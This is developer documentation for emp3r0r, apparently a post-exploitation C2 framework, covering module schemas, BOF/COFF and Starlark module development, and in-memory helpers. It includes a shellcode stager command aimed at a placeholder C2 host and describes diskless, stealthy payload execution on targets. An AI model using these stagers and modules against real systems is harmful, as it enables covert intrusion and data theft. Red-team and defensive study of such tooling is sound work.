# Module JSON Schema (reference)

Single JSON definition drives module execution. Common fields:

```jsonc
{
  "name": "string", // Unique module name (used in UI)
  "description": "string", // Short help text
  "platform": "linux|windows|all", // Target platform
  "arch": "amd64|386|arm64|...", // Target architecture
  "type": "script|binary|coff|starlark", // Execution type
  "entry": "path or command", // Entry point (script path, exe name, etc.)
  "args": [
    // Optional generic args
    { "name": "arg1", "type": "string|int|bool|binary", "default": "" },
  ],

  "script": {
    // For script modules
    "lang": "bash|powershell|python",
    "source": "inline|url|file",
    "body": "...",
  },

  "binary": {
    // For native binaries
    "source": "url or local path",
    "filename": "optional override name",
    "workdir": "optional working directory",
  },

  "coff": {
    // For COFF/BOF modules (powered by praetorian-inc/goffloader)
    "source": "url or local path to .o",
    "export": "function name", // e.g., "main" or "go"
    "args": [{ "name": "pid", "WireType": "INT", "Value": 123 }],
  },
}
```

Notes:

- `type` selects which section is used (`script`, `binary`, or `coff`).
- `coff.args` map to `ResolvedCoffArg` and support `WireType`: `LPSTR`, `LPWSTR`, `INT`, `DWORD`, `QWORD`, `SIZE_T`, `HANDLE`, `PORT`, `UINT`, `BOOL`, `BINARY`.
- `source` can be HTTPS or bundled path.

## Runtime Invocation

Modules are exposed in the console as root commands named by the literal module `name` value. Run them directly with flags:

```bash
<module_name> --flag value --other-flag value
```

Examples:

```bash
listener --action start --stager /tmp/agent --loader /tmp/loader.bin --port 8080 --key my_secret_key --type http
shellcode_stager --DOWNLOAD_HOST <c2-ip> --DOWNLOAD_PORT 8080 --DOWNLOAD_PATH / --DOWNLOAD_KEY my_secret_key --MODULE_PATH "" --DOWNLOADER_MODULE_PATH "" --LISTENER_TYPE HTTP
```

Completion works through Cobra/Carapace for module names and module flags. Flags with fixed choices should complete against their allowed values.

## Developing a Go Module

emp3r0r supports two Go-based module patterns.

### Pattern A: Built-in Go module (agent command implemented in Go)

This is the pattern used by built-in modules such as `listener` and `file_server`.

1. Define module metadata/options in `core/internal/def/modules.go`.
2. Map the module to a C2 command in `core/internal/cc/modules/go_module_registry.go`.
3. Implement the agent-side Cobra command handler in `core/internal/agent/handler/c2cmd.go` or `core/internal/agent/handler/c2cmd_linux.go`.

Codebase examples:

- Module metadata (`Type: "go"`, `Exec: "built-in"`): `core/internal/def/modules.go`
- Auto runner mapping (`builtInGoModules`): `core/internal/cc/modules/go_module_registry.go`
- Agent execution handler (`runListener`, `runFileServer`, etc.): `core/internal/agent/handler/c2cmd_runners.go`

This pattern is ideal when you want first-class, built-in behavior with no custom `config.json` under `core/modules/`.

### Pattern B: Custom module that builds Go artifacts

Custom modules are loaded from `core/modules/<module_name>/config.json` and can use `build` to run arbitrary build commands on C2.

Typical flow:

1. Create `core/modules/<module_name>/config.json`.
2. Set `build` to your Go build command, for example `go build -o module.bin ./cmd/module`.
3. Put the produced file name in `agent_config.files`.
4. Choose runtime type:

- Use `agent_config.type: "elf"` for an in-memory Linux executable payload.
- Use `agent_config.type: "coff"` only for BOF/COFF object modules.

5. Define arguments in `parameters` and `invocation.argv`.

Relevant loader/runtime code:

- Custom module loader: `core/internal/cc/modules/modcustom.go`
- Agent module runtime switch (`python`, `bash`, `elf`, `coff`, ...): `core/internal/agent/modules/mod.go`
- JSON parsing/validation examples (including Go-type fixture): `core/internal/cc/modules/modcustom_test.go`

Minimal COFF example:

```json
{
  "name": "whoami_bof",
  "platform": "windows",
  "arch": "amd64",
  "type": "coff",
  "coff": {
    "source": "https://example.com/whoami.x64.o",
    "export": "main",
    "args": []
  }
}
```

## Linux BOF Support

On Linux, emp3r0r achieves BOF-like modularity by loading ELF object files (`.o`) directly into memory. This allows for stealthy execution of small, specialized modules without touching disk.

The JSON schema remains similar to COFF modules:

```json
{
  "name": "linux_bof_module",
  "platform": "linux",
  "arch": "amd64",
  "type": "coff",
  "coff": {
    "source": "local_bof.o",
    "export": "go",
    "args": []
  }
}
```

## Developing a BOF Module

BOF modules in this repository are regular module folders with `agent_config.type: "coff"` and a compiled object file (`.o`) listed in `agent_config.files`.

Required steps:

1. Create `core/modules/<module_name>/`.
2. Add source code and a `Makefile` that produces a `.o` file.
3. Set `config.json`:
   - `agent_config.type: "coff"`
   - `agent_config.files: ["<your_object>.o"]`
   - `invocation.coff.export` to the exported symbol (commonly `go`)
   - `invocation.coff.args` to map module params to BOF wire types
4. Optionally set `build: "make"` so the object is rebuilt from the console before execution.

Codebase examples:

- Linux hello BOF module:
  - `core/modules/hello_linux/config.json`
  - `core/modules/hello_linux/hello_linux.c`
  - `core/modules/hello_linux/Makefile`
- Linux process handles BOF module:
  - `core/modules/process_list_handles_linux/config.json`
  - `core/modules/process_list_handles_linux/process_list_handles_linux.c`
  - `core/modules/process_list_handles_linux/Makefile`
- Windows BOF module config/artifact:
  - `core/modules/process_list_handles/config.json`
  - `core/modules/process_list_handles/ProcessListHandles.x64.o`

Runtime internals:

- Linux COFF execution path: `core/internal/agent/modules/coff_linux.go`
- Windows COFF execution path: `core/internal/agent/modules/coff_windows.go`

## Starlark Modules (Embedded Scripting Engine)

emp3r0r features an embedded Starlark scripting engine (a Python dialect implemented in Go). This allows you to write Python-like scripting modules that run entirely in memory on the agent without needing Python (or any other interpreter) installed on the target machine.

### Configuration (`config.json`)

To define a Starlark module, set `agent_config.type` to `"starlark"`.

```json
{
  "name": "starlark_example",
  "comment": "Example Starlark module",
  "platform": "generic",
  "agent_config": {
    "exec": "run.star",
    "files": ["run.star"],
    "in_memory": true,
    "type": "starlark",
    "interactive": false
  },
  "parameters": [
    {
      "name": "arg_name",
      "description": "Example parameter",
      "default": "value",
      "type": "string",
      "required": false
    }
  ],
  "invocation": {
    "argv": [
      {
        "param": "arg_name"
      }
    ]
  }
}
```

### Starlark Script Entry Point

Your script (e.g., `run.star`) must define a `main(*args)` function. Inside the script, you can use the global `argv` list containing the arguments defined in the configuration, and access several built-in APIs exposed by the Go agent:

#### Built-in APIs
- `read_file(path)`: Reads a file and returns its content as a string.
- `write_file(path, content)`: Writes string content to a file.
- `list_dir(path)`: Lists directory contents, returning a list of strings.
- `exists(path)`: Returns `True` if the path exists, `False` otherwise.
- `mkdir(path)`: Creates directories recursively.
- `remove(path)`: Removes files or directories recursively.
- `http_get(url)`: Performs an HTTP GET request and returns the response body string.
- `http_post(url, content_type, body)`: Performs an HTTP POST request and returns the response body string.
- `exec_cmd(cmd, args=[...])`: Executes a system command and returns the combined stdout/stderr output.
- `list_processes()`: (Linux only) Lists running processes and returns a list of dictionaries with `pid`, `ppid`, `name`, and `cmdline`.

#### Example Script (`run.star`)
```python
def main(*args):
    print("Executing Starlark module...")
    print("Arguments: " + str(argv))
    
    # Check if a file exists
    if exists("test.txt"):
        content = read_file("test.txt")
        print("Content: " + content)
    else:
        write_file("test.txt", "Hello from Starlark!")
        
    return "Success"
```

## In-Memory Helpers

### System Information (`sysinfo`)

The `sysinfo` command (or `!sysinfo` for agent-side use) provides a comprehensive overview of the target system, including OS details, hardware info, and networking configuration, all collected with minimal overhead.

### Memory-Backed File System (`mem://`)

emp3r0r implements a transparent, memory-backed file system for agent operations.

- **Prefix**: Use the `mem://` prefix to target memory storage (e.g., `put --src local_file --dst mem:///remote_name`).
- **Encryption**: Files are transparently encrypted in memory.
- **Auto-spill**: If memory consumption exceeds limits, files automatically spill to encrypted disk storage.
